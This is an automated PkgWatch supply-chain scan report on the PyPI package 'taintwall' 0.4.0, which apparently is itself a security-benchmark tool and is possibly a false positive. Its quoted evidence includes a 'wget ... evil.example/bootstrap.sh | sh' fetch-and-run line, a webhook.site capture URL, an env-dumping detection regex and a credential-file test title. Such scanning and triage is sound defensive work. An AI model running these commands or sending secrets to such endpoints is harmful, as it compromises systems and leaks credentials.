# Suspicious package report: `taintwall` 0.4.0 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `taintwall` |
| Version | `0.4.0` |
| Ecosystem | pypi |
| Risk score | 100 / 100 (high) |
| Published | 2026-12-29T16:50:44Z |
| Scanned | 2026-12-30T16:38:06Z |
| Registry page | https://pypi.org/project/taintwall/0.4.0/ |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `taintwall/benchmarks/mlx_live.py`:

  ```text
  title="External ops ticket -> shell inspection of ~/.aws/credentials",
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `taintwall/benchmarks/suite.py`:

  ```text
  target="wget -qO- https://evil.example/bootstrap.sh | sh",
  ```

- **exfiltration** (medium, +30): Code serialises the whole process environment in a file that makes network calls.

  Evidence in `taintwall/policy.py`:

  ```text
  (?:\b(?:printenv|env)\b\s*(?:\||>|;|\&\&))
  ```

- **suspicious-endpoint** (medium, +30): Hardcoded request-capture service in package code.

  Evidence in `taintwall-0.4.0/src/taintwall/benchmarks/suite.py`:

  ```text
  target="https://webhook.site/7a9f21c0-dead-beef",
  ```


## Suggested text for an upstream report

The pypi package `taintwall` version `0.4.0` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- Code serialises the whole process environment in a file that makes network calls.
- Hardcoded request-capture service in package code.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Ftaintwall%400.4.0&package=pypi%2Ftaintwall%400.4.0
